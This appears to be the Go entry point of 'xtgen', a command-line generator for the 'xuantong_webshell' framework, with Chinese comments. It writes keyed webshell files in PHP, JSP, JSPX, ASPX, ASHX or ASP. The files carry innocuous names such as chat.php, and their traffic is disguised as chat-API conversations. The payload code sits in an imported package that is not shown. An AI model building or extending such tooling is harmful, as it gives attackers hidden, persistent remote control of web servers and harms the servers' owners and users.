// Command xtgen 生成 xuantong_webshell 马文件（独立于 master 的本地生成工具）。
//
// 用法：
//
//	xtgen -lang php  -k <16位密钥> -o chat.php
//	xtgen -lang jsp  -k <16位密钥> -o chat.jsp
//	xtgen -lang jspx -k <16位密钥> -o chat.jspx
//	xtgen -lang aspx -k <16位密钥> -o chat.aspx
//	xtgen -lang ashx -k <16位密钥> -o chat.ashx
//	xtgen -lang asp  -k <16位密钥> -o chat.asp
package main

import (
	"flag"
	"fmt"
	"os"

	"xuantong/webshelllistener/engines/xt/gen"
)

func main() {
	lang := flag.String("lang", "php", "脚本类型：php / jsp / jspx / aspx / ashx / asp")
	key := flag.String("k", "", "16 位线协议密钥（同时派生伪装对话用的 API Key）")
	out := flag.String("o", "", "输出文件（缺省用生成器给的文件名）")
	flag.Parse()

	if *key == "" {
		fmt.Fprintln(os.Stderr, "缺少 -k <16 位密钥>")
		flag.Usage()
		os.Exit(2)
	}
	sh, err := gen.Generate(*lang, *key, "")
	if err != nil {
		fmt.Fprintln(os.Stderr, "生成失败:", err)
		os.Exit(1)
	}
	name := *out
	if name == "" {
		name = sh.Filename
	}
	if err := os.WriteFile(name, sh.Data, 0o644); err != nil {
		fmt.Fprintln(os.Stderr, "写文件失败:", err)
		os.Exit(1)
	}
	fmt.Printf("已生成 %s（%d 字节，%s）\n", name, len(sh.Data), sh.Codec)
}
